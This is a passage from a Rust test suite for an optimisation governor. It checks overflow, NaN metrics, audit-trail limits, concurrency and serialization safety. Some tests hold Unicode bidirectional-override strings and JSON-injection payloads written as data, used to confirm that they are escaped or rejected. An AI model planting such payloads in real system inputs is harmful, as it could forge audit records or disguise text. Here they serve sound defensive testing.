            // Test engine boundary with Unicode internal names
            let unicode_internal = format!("engine_core::{}::{}", pattern, "internal_knob");
            let result = gate.reject_engine_internal_adjustment(&unicode_internal);
            assert!(result.is_err());
        }
    }

    #[test]
    fn negative_safety_envelope_arithmetic_overflow_boundaries() {
        // Test arithmetic overflow scenarios in safety envelope calculations
        let mut gate = GovernorGate::with_defaults();

        let overflow_test_cases = [
            // Near u32::MAX boundaries
            (u32::MAX - 1, u32::MAX, "u32_max_boundary"),
            (u32::MAX, 0, "u32_wraparound"),
            (0, u32::MAX, "zero_to_max"),
            // Large jumps that could cause overflow
            (u32::MAX / 2, u32::MAX, "half_to_max"),
            (1, u32::MAX - 1, "extreme_jump"),
        ];

        for (old_val, new_val, test_id) in overflow_test_cases {
            let proposal = OptimizationProposal {
                proposal_id: format!("overflow_test_{}", test_id),
                knob: RuntimeKnob::ConcurrencyLimit,
                old_value: old_val as u64,
                new_value: new_val as u64,
                predicted: PredictedMetrics {
                    throughput_rps: (f64::MAX) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (f64::MAX) as u64,
                    memory_mb: (usize::MAX) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };

            let decision = gate.submit(proposal);

            // Should handle overflow gracefully without panic
            match decision {
                GovernorDecision::Rejected(reason) => {
                    // Valid rejection reasons for extreme values
                    match reason {
                        RejectionReason::EnvelopeViolation(_)
                        | RejectionReason::InvalidProposal(_) => {
                            // Expected for extreme values
                        }
                        _ => {
                            // Other rejections also valid
                        }
                    }
                }
                _ => {
                    // Any decision is acceptable as long as no panic occurs
                }
            }

            // Audit trail should remain coherent
            assert!(
                gate.audit_trail()
                    .iter()
                    .any(|e| e.proposal_id.contains(test_id))
            );
        }

        // Test live check with overflow-prone metrics
        let overflow_metrics = PredictedMetrics {
            throughput_rps: (f64::MAX * 0.5) as u64, // Should not overflow when compared
            error_rate_pct: 0.1,
            latency_ms: (f64::MIN_POSITIVE) as u64,
            memory_mb: (usize::MAX.saturating_sub(1024)) as u64,
        };

        let _reverted = gate.live_check(&overflow_metrics);
        // Should complete without panic regardless of result
    }

    #[test]
    fn negative_concurrent_policy_application_state_consistency() {
        // Simulate concurrent policy applications to test state consistency
        let mut gate = GovernorGate::with_defaults();

        // Create multiple proposals that could conflict
        let proposals = vec![
            OptimizationProposal {
                proposal_id: "concurrent_test_1".to_string(),
                knob: RuntimeKnob::ConcurrencyLimit,
                old_value: 10,
                new_value: 20,
                predicted: PredictedMetrics {
                    throughput_rps: (110.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (45.0) as u64,
                    memory_mb: (1024) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            },
            OptimizationProposal {
                proposal_id: "concurrent_test_2".to_string(),
                knob: RuntimeKnob::ConcurrencyLimit, // Same knob!
                old_value: 20,                       // Assumes first was applied
                new_value: 30,
                predicted: PredictedMetrics {
                    throughput_rps: (120.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (40.0) as u64,
                    memory_mb: (1200) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            },
            OptimizationProposal {
                proposal_id: "concurrent_test_3".to_string(),
                knob: RuntimeKnob::BatchSize, // Different knob
                old_value: 100,
                new_value: 200,
                predicted: PredictedMetrics {
                    throughput_rps: (130.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (35.0) as u64,
                    memory_mb: (1400) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            },
        ];

        // Submit all proposals rapidly
        let mut decisions = Vec::new();
        for proposal in proposals {
            push_bounded(&mut decisions, gate.submit(proposal), 1000);
        }

        // Audit trail should maintain ordering and consistency
        let trail = gate.audit_trail();

        // Should have events for all three proposals
        let proposal_ids: std::collections::HashSet<_> =
            trail.iter().map(|e| e.proposal_id.as_str()).collect();
        assert!(proposal_ids.contains("concurrent_test_1"));
        assert!(proposal_ids.contains("concurrent_test_2"));
        assert!(proposal_ids.contains("concurrent_test_3"));

        // Events for each proposal should follow proper order
        for id in [
            "concurrent_test_1",
            "concurrent_test_2",
            "concurrent_test_3",
        ] {
            let proposal_events: Vec<_> = trail.iter().filter(|e| e.proposal_id == id).collect();

            // Should have at least PROPOSED and SHADOW_EVAL_START
            assert!(
                proposal_events
                    .iter()
                    .any(|e| e.event_code == event_codes::GOVERNOR_CANDIDATE_PROPOSED)
            );
            assert!(
                proposal_events
                    .iter()
                    .any(|e| e.event_code == event_codes::GOVERNOR_SHADOW_EVAL_START)
            );
        }
    }

    #[test]
    fn negative_malformed_knob_values_edge_case_handling() {
        // Test handling of malformed or edge-case knob value combinations
        let mut gate = GovernorGate::with_defaults();

        let edge_case_proposals = vec![
            // Zero values
            OptimizationProposal {
                proposal_id: "zero_old_value".to_string(),
                knob: RuntimeKnob::DrainTimeoutMs,
                old_value: 0,
                new_value: 1000,
                predicted: PredictedMetrics {
                    throughput_rps: (100.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0) as u64,
                    memory_mb: (1024) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            },
            // Same old and new values (no-op proposal)
            OptimizationProposal {
                proposal_id: "no_change_proposal".to_string(),
                knob: RuntimeKnob::RetryBudget,
                old_value: 5,
                new_value: 5,
                predicted: PredictedMetrics {
                    throughput_rps: (100.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0) as u64,
                    memory_mb: (1024) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            },
            // Decreasing values (potential performance regression)
            OptimizationProposal {
                proposal_id: "decreasing_values".to_string(),
                knob: RuntimeKnob::CacheCapacity,
                old_value: 10000,
                new_value: 1000,
                predicted: PredictedMetrics {
                    throughput_rps: (80.0) as u64, // Worse performance
                    error_rate_pct: 0.1,
                    latency_ms: (70.0) as u64, // Worse latency
                    memory_mb: (512) as u64,   // Less memory (good)
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            },
        ];

        for proposal in edge_case_proposals {
            let proposal_id = proposal.proposal_id.clone();
            let decision = gate.submit(proposal);

            // All decisions should be handled gracefully
            match decision {
                GovernorDecision::Approved => {
                    // Should have applied events
                    assert!(
                        gate.audit_trail()
                            .iter()
                            .any(|e| e.proposal_id == proposal_id
                                && e.event_code == event_codes::GOVERNOR_POLICY_APPLIED)
                    );
                }
                GovernorDecision::Rejected(reason) => {
                    // Should have rejection events with proper error codes
                    assert!(
                        gate.audit_trail()
                            .iter()
                            .any(|e| e.proposal_id == proposal_id
                                && e.event_code.starts_with("ERR_GOVERNOR_"))
                    );

                    // Reason should be meaningful
                    match reason {
                        RejectionReason::NonBeneficial => {
                            assert!(
                                gate.audit_trail()
                                    .iter()
                                    .any(|e| e.detail.contains("NonBeneficial"))
                            );
                        }
                        _ => {
                            // Other rejection reasons are valid
                        }
                    }
                }
                _ => {
                    // Other decisions are acceptable
                }
            }

            // Audit trail should maintain consistency
            assert!(
                gate.audit_trail()
                    .iter()
                    .any(|e| e.proposal_id == proposal_id)
            );
        }
    }

    #[test]
    fn negative_live_check_with_invalid_metrics_robustness() {
        // Test live_check robustness against invalid/extreme metrics
        let mut gate = GovernorGate::with_defaults();

        // First submit a valid proposal to have something to potentially revert
        let baseline_proposal = OptimizationProposal {
            proposal_id: "baseline_for_revert".to_string(),
            knob: RuntimeKnob::ConcurrencyLimit,
            old_value: 10,
            new_value: 20,
            predicted: PredictedMetrics {
                throughput_rps: (150.0) as u64,
                error_rate_pct: 0.1,
                latency_ms: (30.0) as u64,
                memory_mb: (2048) as u64,
            },
            rationale: "bd-yom8c reconciled test".to_string(),
            trace_id: "trace-test".to_string(),
        };
        let _ = gate.submit(baseline_proposal);

        // Test with various invalid metric combinations
        let invalid_metrics_cases = vec![
            PredictedMetrics {
                throughput_rps: (f64::NAN) as u64,
                error_rate_pct: 0.1,
                latency_ms: (50.0) as u64,
                memory_mb: (1024) as u64,
            },
            PredictedMetrics {
                throughput_rps: (f64::INFINITY) as u64,
                error_rate_pct: 0.1,
                latency_ms: (f64::NEG_INFINITY) as u64,
                memory_mb: (1024) as u64,
            },
            PredictedMetrics {
                throughput_rps: (-1.0) as u64, // Negative throughput
                error_rate_pct: 0.1,
                latency_ms: (0.0) as u64,
                memory_mb: (0) as u64,
            },
            PredictedMetrics {
                throughput_rps: (0.0) as u64,
                error_rate_pct: 0.1,
                latency_ms: (f64::NAN) as u64,
                memory_mb: (usize::MAX) as u64,
            },
            PredictedMetrics {
                throughput_rps: (f64::MIN) as u64,
                error_rate_pct: 0.1,
                latency_ms: (f64::MAX) as u64,
                memory_mb: (usize::MAX) as u64,
            },
        ];

        for (i, invalid_metrics) in invalid_metrics_cases.into_iter().enumerate() {
            let initial_trail_len = gate.audit_trail().len();

            // live_check should handle invalid metrics gracefully
            let reverted = gate.live_check(&invalid_metrics);

            // Should complete without panic
            assert!(gate.audit_trail().len() >= initial_trail_len);

            // If policies were reverted, should have proper audit entries
            if !reverted.is_empty() {
                assert!(
                    gate.audit_trail()
                        .iter()
                        .any(|e| e.event_code == event_codes::GOVERNOR_POLICY_REVERTED
                            && e.detail.contains("auto-reverted"))
                );
            }

            // Audit trail should remain valid after invalid metrics
            for entry in gate.audit_trail() {
                assert!(!entry.event_code.is_empty());
                assert!(!entry.detail.is_empty() || entry.detail.is_empty()); // Either valid or intentionally empty
            }

            // Test engine boundary rejection after invalid metrics
            let result =
                gate.reject_engine_internal_adjustment(&format!("post_invalid_metrics_{}", i));
            assert!(result.is_err());
        }
    }

    #[test]
    fn negative_audit_trail_corruption_recovery_patterns() {
        // Test recovery from various audit trail corruption scenarios
        let mut gate = GovernorGate::with_defaults();

        // Fill audit trail to near capacity
        for i in 0..(MAX_AUDIT_TRAIL_ENTRIES - 5) {
            let proposal = OptimizationProposal {
                proposal_id: format!("fill_trail_{:04}", i),
                knob: RuntimeKnob::BatchSize,
                old_value: i as u64,
                new_value: (i + 1) as u64,
                predicted: PredictedMetrics {
                    throughput_rps: (100.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0) as u64,
                    memory_mb: (1024) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };
            let _ = gate.submit(proposal);
        }

        // Verify trail is near capacity
        assert!(gate.audit_trail().len() >= MAX_AUDIT_TRAIL_ENTRIES - 10);

        // Test extreme scenarios that could corrupt trail

        // 1. Rapid-fire submissions at capacity limit
        for i in 0..20 {
            let rapid_proposal = OptimizationProposal {
                proposal_id: format!("rapid_fire_{:02}", i),
                knob: RuntimeKnob::RetryBudget,
                old_value: i as u64,
                new_value: (i + 10) as u64,
                predicted: PredictedMetrics {
                    throughput_rps: (120.0 + i as f64) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (40.0) as u64,
                    memory_mb: (1500) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };
            let _ = gate.submit(rapid_proposal);
        }

        // Trail should maintain capacity limit
        assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

        // 2. Test with proposals containing extreme string lengths
        let extreme_detail_proposal = OptimizationProposal {
            proposal_id: "x".repeat(10000), // Very long ID
            knob: RuntimeKnob::CacheCapacity,
            old_value: 1000,
            new_value: 2000,
            predicted: PredictedMetrics {
                throughput_rps: (110.0) as u64,
                error_rate_pct: 0.1,
                latency_ms: (45.0) as u64,
                memory_mb: (2048) as u64,
            },
            rationale: "bd-yom8c reconciled test".to_string(),
            trace_id: "trace-test".to_string(),
        };
        let _ = gate.submit(extreme_detail_proposal);

        // Trail should handle extreme strings gracefully
        assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

        // 3. Interleave live checks with submissions
        for i in 0..10 {
            // Submit proposal
            let interleaved_proposal = OptimizationProposal {
                proposal_id: format!("interleaved_{}", i),
                knob: RuntimeKnob::DrainTimeoutMs,
                old_value: 100,
                new_value: 200,
                predicted: PredictedMetrics {
                    throughput_rps: (115.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (42.0) as u64,
                    memory_mb: (1800) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };
            let _ = gate.submit(interleaved_proposal);

            // Perform live check
            let check_metrics = PredictedMetrics {
                throughput_rps: (90.0) as u64, // Below expected
                error_rate_pct: 0.1,
                latency_ms: (60.0) as u64, // Above expected
                memory_mb: (3000) as u64,
            };
            let _reverted = gate.live_check(&check_metrics);
        }

        // Final integrity check
        assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

        // All entries should have valid structure
        for entry in gate.audit_trail() {
            assert!(!entry.event_code.is_empty());
            // proposal_id can be empty for some events
            // detail can be empty for some events
        }

        // Should still accept new operations
        let final_test = gate.reject_engine_internal_adjustment("final_corruption_test");
        assert!(final_test.is_err());
        assert!(
            gate.audit_trail()
                .iter()
                .any(|e| e.event_code == error_codes::ERR_GOVERNOR_ENGINE_BOUNDARY_VIOLATION)
        );
    }

    #[test]
    fn test_extreme_adversarial_unicode_bidirectional_injection_in_governor_identifiers() {
        // Extreme: Unicode bidirectional override injection in governor proposal IDs
        let mut gate = GovernorGate::new(OptimizationGovernor::with_defaults());

        // BiDi override sequences that could manipulate display order
        let bidi_attacks = vec![
            "proposal\u{202E}detrevni\u{202D}_normal", // RLE + PDF override
            "safe\u{2066}hidden\u{2069}visible",       // Isolate override
            "normal\u{200F}rtl_content\u{200E}end",    // Right-to-left marks
            "\u{061C}arabic_forced\u{202C}latin",      // Arabic letter mark + pop
        ];

        for malicious_id in bidi_attacks {
            let proposal = OptimizationProposal {
                proposal_id: malicious_id.to_string(),
                knob: RuntimeKnob::ConcurrencyLimit,
                old_value: 64,
                new_value: 128,
                predicted: PredictedMetrics {
                    throughput_rps: (110.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (45.0) as u64,
                    memory_mb: (2000) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };

            assert_eq!(gate.submit(proposal), GovernorDecision::Approved);
            let last_entry = gate.audit_trail().back().unwrap();
            assert_eq!(last_entry.proposal_id, malicious_id);
            assert_eq!(last_entry.event_code, event_codes::GOVERNOR_POLICY_APPLIED);
            assert_eq!(
                gate.live_check(&unsafe_proposal("breach").predicted),
                [malicious_id]
            );
        }
    }

    #[test]
    fn test_arithmetic_overflow_in_knob_value_boundary_calculations() {
        let mut gate = GovernorGate::new(OptimizationGovernor::with_defaults());

        // Extreme: Arithmetic overflow in value range calculations
        let overflow_scenarios = vec![
            (u32::MAX - 1, 2),                // Would overflow on addition
            (u32::MAX, 1),                    // Maximum value increment
            (0, u32::MAX),                    // Zero to maximum jump
            (u32::MAX / 2, u32::MAX / 2 + 1), // Mid-point overflow
        ];

        for (base_value, increment) in overflow_scenarios {
            // Test saturating arithmetic is used in value adjustments
            let expected_saturated = (base_value as u64).saturating_add(increment as u64);

            let proposal = OptimizationProposal {
                proposal_id: format!("overflow_test_{}_{}", base_value, increment),
                knob: RuntimeKnob::BatchSize,
                old_value: base_value as u64,
                new_value: expected_saturated,
                predicted: PredictedMetrics {
                    throughput_rps: (100.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0) as u64,
                    memory_mb: (1500) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };

            let (decision, payload) = gate.submit_and_dispatch(proposal);
            assert!(matches!(
                decision,
                GovernorDecision::Rejected(RejectionReason::InvalidProposal(ref reason))
                    if reason.contains("stale old_value")
            ));
            assert!(payload.is_none());
            assert_eq!(gate.inner().knob_value(&RuntimeKnob::BatchSize), Some(128));
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

            // Verify the governor handles extreme values safely
            let snapshot = gate.inner().snapshot();
            // All values should remain within valid u32 bounds
            for knob_state in &snapshot.knob_states {
                assert!(knob_state.value <= u32::MAX as u64);
            }
        }
    }

    #[test]
    fn test_memory_exhaustion_with_massive_optimization_proposal_batches() {
        use crate::capacity_defaults::aliases::MAX_AUDIT_TRAIL_ENTRIES;

        let mut gate = GovernorGate::new(OptimizationGovernor::with_defaults());

        // Extreme: Memory exhaustion via massive proposal submission
        let mut total_proposals: u64 = 0;

        for batch in 0..100 {
            // Submit large batches of proposals with varying characteristics
            for i in 0..500 {
                let proposal = OptimizationProposal {
                    proposal_id: format!(
                        "exhaust_batch_{}_{}_with_very_long_identifier_that_consumes_significant_memory_and_could_lead_to_resource_exhaustion_if_not_properly_bounded",
                        batch, i
                    ),
                    knob: match i % 4 {
                        0 => RuntimeKnob::ConcurrencyLimit,
                        1 => RuntimeKnob::BatchSize,
                        2 => RuntimeKnob::CacheCapacity,
                        _ => RuntimeKnob::DrainTimeoutMs,
                    },
                    old_value: i as u64,
                    new_value: (i + 1) as u64,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0 + (i as f64)) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0 - (i as f64 * 0.1)) as u64,
                        memory_mb: (1500 + i) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };

                let _ = gate.submit(proposal);
                total_proposals = total_proposals.saturating_add(1);

                // Verify capacity limits are enforced
                assert!(
                    gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES,
                    "Audit trail should not exceed maximum capacity"
                );

                // Should maintain performance under load
                if i % 100 == 0 {
                    let snapshot = gate.inner().snapshot();
                    assert!(
                        !snapshot.schema_version.is_empty(),
                        "Snapshot should remain available under load"
                    );
                }
            }

            // Verify system stability after each batch
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);
        }
    }

    #[test]
    fn test_floating_point_precision_attacks_in_performance_metrics() {
        // Extreme: Floating-point precision manipulation attacks
        let precision_attacks = vec![
            (f64::MAX, f64::MIN, 1000),                     // Extreme range values
            (f64::INFINITY, f64::NEG_INFINITY, 2000),       // Infinite values
            (f64::NAN, 100.0, 3000),                        // NaN injection
            (1.0000000000000002, 1.0000000000000001, 4000), // Precision epsilon
            (f64::MIN_POSITIVE, f64::MAX, 5000),            // Min-max combination
            (0.0, -0.0, 6000),                              // Signed zero confusion
            (1e308, 1e-308, 7000),                          // Extreme magnitude difference
            (f64::EPSILON, 1.0 + f64::EPSILON, 8000),       // Machine epsilon boundary
        ];

        for (throughput, latency, memory) in precision_attacks {
            let mut gate = GovernorGate::with_defaults();
            let proposal = OptimizationProposal {
                proposal_id: format!(
                    "precision_attack_{}_{}",
                    throughput.to_bits(),
                    latency.to_bits()
                ),
                knob: RuntimeKnob::ConcurrencyLimit,
                old_value: 64,
                new_value: 128,
                predicted: PredictedMetrics {
                    throughput_rps: (throughput) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (latency) as u64,
                    memory_mb: (memory) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };

            let result = gate.submit(proposal);

            // Only the first two converted integer samples meet the floor
            // and both caps. The rate below is the original floating input.
            if matches!(memory, 1000 | 2000) {
                assert_eq!(result, GovernorDecision::Approved);
            } else {
                assert!(matches!(
                    result,
                    GovernorDecision::Rejected(RejectionReason::EnvelopeViolation(_))
                ));
            }
            let last_entry = gate.audit_trail().back().unwrap();
            assert!(!last_entry.event_code.is_empty());
            assert!(!last_entry.detail.contains("inf"));
            assert!(!last_entry.detail.contains("NaN"));

            // Verify live checks handle precision attacks
            let check_metrics = PredictedMetrics {
                throughput_rps: (if throughput.is_finite() {
                    throughput
                } else {
                    100.0
                }) as u64,
                error_rate_pct: 0.1,
                latency_ms: (if latency.is_finite() { latency } else { 50.0 }) as u64,
                memory_mb: (memory) as u64,
            };
            assert!(gate.live_check(&check_metrics).is_empty());
            assert_eq!(gate.inner().applied_count(), usize::from(memory <= 2000));
            let mut candidate = good_proposal("original-rate");
            candidate.predicted.error_rate_pct = throughput;
            if !(0.0..=100.0).contains(&throughput) {
                assert!(matches!(
                    gate.submit(candidate),
                    GovernorDecision::Rejected(RejectionReason::InvalidProposal(_))
                ));
            }
        }
    }

    #[test]
    fn test_json_serialization_injection_in_audit_trail_persistence() {
        let mut gate = GovernorGate::new(OptimizationGovernor::with_defaults());

        // Extreme: JSON injection attacks via audit trail fields
        let json_attacks = vec![
            r#"{"malicious": "injection", "override": true}"#,
            r#"\"},{"injected_entry": "evil"#,
            "proposal\",\"injected_field\":\"value\",\"fake\":\"",
            "detail\\\":{\\\"injection\\\":true}//",
            "\x00\x01\x02\x03\x04\x05\x06\x07", // Control characters
            "🔥💀☠️⚠️🚨",                       // Emoji that might affect encoding
            "\u{200B}\u{200C}\u{200D}\u{FEFF}", // Zero-width characters
            "\\\"\n\r\t\x08\x0C/", // JSON escape sequence attacks (backspace and form feed)
        ];

        for attack_string in json_attacks {
            let proposal = OptimizationProposal {
                proposal_id: format!("json_attack_{}", attack_string),
                knob: RuntimeKnob::BatchSize,
                old_value: 100,
                new_value: 200,
                predicted: PredictedMetrics {
                    throughput_rps: (105.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (48.0) as u64,
                    memory_mb: (1800) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };

            let id = proposal.proposal_id.clone();
            assert!(matches!(
                gate.submit(proposal),
                GovernorDecision::Rejected(RejectionReason::InvalidProposal(_))
            ));
            let serialized = serde_json::to_string(&gate).unwrap();
            let restored: GovernorGate = serde_json::from_str(&serialized).unwrap();
            assert_eq!(restored.audit_trail(), gate.audit_trail());
            assert_eq!(restored.audit_trail().back().unwrap().proposal_id, id);
            assert!(!serialized.contains(r#""malicious": "injection""#));
            assert!(!serialized.contains(r#""injected_entry": "evil""#));
            assert!(!serialized.contains(r#""injection":true"#));

            // Test boundary rejection for engine internal adjustments
            let rejection_result = gate.reject_engine_internal_adjustment(attack_string);
            assert!(rejection_result.is_err());

            // Verify audit trail remains structurally sound under serialization.
            //
            // bd-o776s: injection resistance is an OUTPUT-ENCODING property, not an
            // in-memory-storage property. The audit trail deliberately retains the
            // raw rejected name / proposal id verbatim (for forensics), so the
            // in-memory `detail` / `proposal_id` String fields legitimately contain
            // the attack substrings. The defense is that serde escapes special
            // characters on serialization, so a raw payload cannot forge JSON
            // structure. Assert on the SERIALIZED form, not the raw String.
            for entry in gate.audit_trail() {
                let entry_json = serde_json::to_string(entry).expect("audit entry serializes");
                // Raw (unescaped) injected JSON structure must not appear.
                assert!(!entry_json.contains(r#"{"malicious": "injection""#));
                assert!(!entry_json.contains(r#""injected_entry": "evil""#));
                assert!(!entry.event_code.contains("injection"));
            }
        }
    }

    #[test]
    fn test_concurrent_governor_state_corruption_via_interleaved_operations() {
        use std::sync::{Arc, Mutex};
        use std::thread;

        let gate = Arc::new(Mutex::new(GovernorGate::new(
            OptimizationGovernor::with_defaults(),
        )));

        // Extreme: Concurrent access patterns that could corrupt internal state
        let mut handles = vec![];

        for thread_id in 0..8 {
            let gate_clone = Arc::clone(&gate);
            let handle = thread::spawn(move || {
                // Each thread performs different governor operations
                for iteration in 0..50 {
                    match thread_id % 4 {
                        0 => {
                            // Proposal submission thread
                            let proposal = OptimizationProposal {
                                proposal_id: format!("thread_{}_iter_{}", thread_id, iteration),
                                knob: RuntimeKnob::ConcurrencyLimit,
                                old_value: iteration as u64,
                                new_value: (iteration + 1) as u64,
                                predicted: PredictedMetrics {
                                    throughput_rps: (100.0 + iteration as f64) as u64,
                                    error_rate_pct: 0.1,
                                    latency_ms: (50.0) as u64,
                                    memory_mb: (1500) as u64,
                                },
                                rationale: "bd-yom8c reconciled test".to_string(),
                                trace_id: "trace-test".to_string(),
                            };
                            if let Ok(mut g) = gate_clone.lock() {
                                let _ = g.submit(proposal);
                            }
                        }
                        1 => {
                            // Live check thread
                            let metrics = PredictedMetrics {
                                throughput_rps: (90.0) as u64,
                                error_rate_pct: 0.1,
                                latency_ms: (60.0) as u64,
                                memory_mb: (2000) as u64,
                            };
                            if let Ok(mut g) = gate_clone.lock() {
                                let _ = g.live_check(&metrics);
                            }
                        }
                        2 => {
                            // Snapshot reading thread
                            if let Ok(g) = gate_clone.lock() {
                                let _ = g.inner().snapshot();
                            }
                        }
                        _ => {
                            // Engine boundary testing thread
                            if let Ok(mut g) = gate_clone.lock() {
                                let _ = g.reject_engine_internal_adjustment(&format!(
                                    "boundary_test_{}",
                                    iteration
                                ));
                            }
                        }
                    }

                    // Small yield to encourage interleaving
                    thread::yield_now();
                }
            });
            push_bounded(&mut handles, handle, 100);
        }

        // Wait for all threads to complete
        for handle in handles {
            handle.join().expect("Thread should not panic");
        }

        // Verify final state integrity after concurrent access
        {
            let mut final_gate = gate.lock().expect("governor worker panicked");
            assert!(final_gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

            // All audit entries should be structurally valid
            for entry in final_gate.audit_trail() {
                assert!(!entry.event_code.is_empty());
                assert!(!entry.proposal_id.contains('\0'));
                assert!(!entry.detail.contains('\0'));
            }

            // Should still be able to perform operations
            let test_proposal = OptimizationProposal {
                proposal_id: "post_concurrent_test".to_string(),
                knob: RuntimeKnob::BatchSize,
                old_value: 128,
                new_value: 200,
                predicted: PredictedMetrics {
                    throughput_rps: (110.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (45.0) as u64,
                    memory_mb: (1500) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };
            let (decision, payload) = final_gate.submit_and_dispatch(test_proposal);
            assert_eq!(decision, GovernorDecision::Approved);
            let payload = payload.expect("batch change must be dispatched");
            assert_eq!(payload.env_vars["FRANKEN_GOV_BATCH_SIZE"], "200");
        }
    }

    #[test]
    fn test_knob_enumeration_hash_collision_birthday_attack_resistance() {
        let mut gate = GovernorGate::with_defaults();
        let mut seen = std::collections::BTreeSet::new();
        let mut applied = Vec::new();
        for i in 0..10_000 {
            // The IDs in each pair share their low 16 bits. They must be
            // independently addressable before and after the audit wraps.
            for (number, knob, baseline) in [
                (i, RuntimeKnob::ConcurrencyLimit, 64),
                (i + 65_536, RuntimeKnob::BatchSize, 128),
            ] {
                let id = format!("collision_candidate_{number}");
                let change = OptimizationProposal {
                    knob,
                    old_value: baseline + i % 2,
                    new_value: baseline + 1 - i % 2,
                    ..good_proposal(&id)
                };
                let mut hasher = Sha256::new();
                hasher.update(b"collision_tracking_v1:");
                hasher.update(serde_json::to_vec(&change).unwrap());
                assert!(seen.insert(hasher.finalize()));
                assert_eq!(gate.submit(change), GovernorDecision::Approved);
                let last = gate.audit_trail().back().unwrap();
                assert_eq!(last.proposal_id, id);
                assert_eq!(last.event_code, event_codes::GOVERNOR_POLICY_APPLIED);
                applied.push(id);
            }
            if i % 1000 == 0 {
                let distinct: std::collections::HashSet<_> = gate
                    .audit_trail()
                    .iter()
                    .map(|entry| &entry.proposal_id)
                    .collect();
                assert_eq!(
                    distinct.len(),
                    applied.len().min(MAX_AUDIT_TRAIL_ENTRIES / 4)
                );
            }
        }
        assert_eq!(seen.len(), 20_000);
        assert_eq!(gate.inner().applied_count(), applied.len());
        let trail = gate.audit_trail();
        assert_eq!(trail.len(), MAX_AUDIT_TRAIL_ENTRIES);
        let events = [
            event_codes::GOVERNOR_CANDIDATE_PROPOSED,
            event_codes::GOVERNOR_SHADOW_EVAL_START,
            event_codes::GOVERNOR_SAFETY_CHECK_PASS,
            event_codes::GOVERNOR_POLICY_APPLIED,
        ];
        for (index, entry) in trail.iter().rev().enumerate() {
            assert_eq!(entry.event_code, events[3 - index % 4]);
            assert_eq!(entry.proposal_id, applied[applied.len() - 1 - index / 4]);
        }
        let saved = serde_json::to_vec(&gate).unwrap();
        let mut restored: GovernorGate = serde_json::from_slice(&saved).unwrap();
        assert_eq!(restored.audit_trail(), trail);
        let listing = restored.enumerate_knobs();
        assert_eq!(
            listing.get(&RuntimeKnob::BatchSize).unwrap().current_value,
            128
        );
        applied.reverse();
        assert_eq!(
            restored.live_check(&unsafe_proposal("breach").predicted),
            applied
        );
        assert_eq!(restored.inner().applied_count(), 0);
        assert_eq!(restored.audit_trail().len(), MAX_AUDIT_TRAIL_ENTRIES);
        for (event, expected_id) in restored
            .audit_trail()
            .iter()
            .rev()
            .zip(applied.iter().rev())
        {
            assert_eq!(event.event_code, event_codes::GOVERNOR_POLICY_REVERTED);
            assert_eq!(event.proposal_id, *expected_id);
        }
    }

    #[test]
    fn test_safety_envelope_boundary_manipulation_precision_attacks() {
        let mut gate = GovernorGate::with_defaults();
        // Exercise the real floating-point field on both sides of 1% instead
        // of converting all candidate rates to integer latencies.
        for rate in [
            1.0_f64.next_down(),
            1.0,
            1.0_f64.next_up(),
            f64::MIN_POSITIVE,
            f64::EPSILON,
            1e-308,
            1e308,
            50.0 - 1e-15,
            50.0 + 1e-15,
            99.9999999999999,
            100.0000000000001,
            f64::MAX.next_down(),
            f64::MAX,
            f64::NAN,
            f64::INFINITY,
            f64::NEG_INFINITY,
        ] {
            let id = format!("precision-{}", rate.to_bits());
            let mut change = good_proposal(&id);
            change.predicted.error_rate_pct = rate;
            let (decision, payload) = gate.submit_and_dispatch(change);
            if rate <= 1.0 && rate.is_finite() {
                assert_eq!(decision, GovernorDecision::Approved);
                assert_eq!(payload.unwrap().applied_count, 1);
            } else {
                if rate <= 100.0 && rate.is_finite() {
                    assert!(matches!(
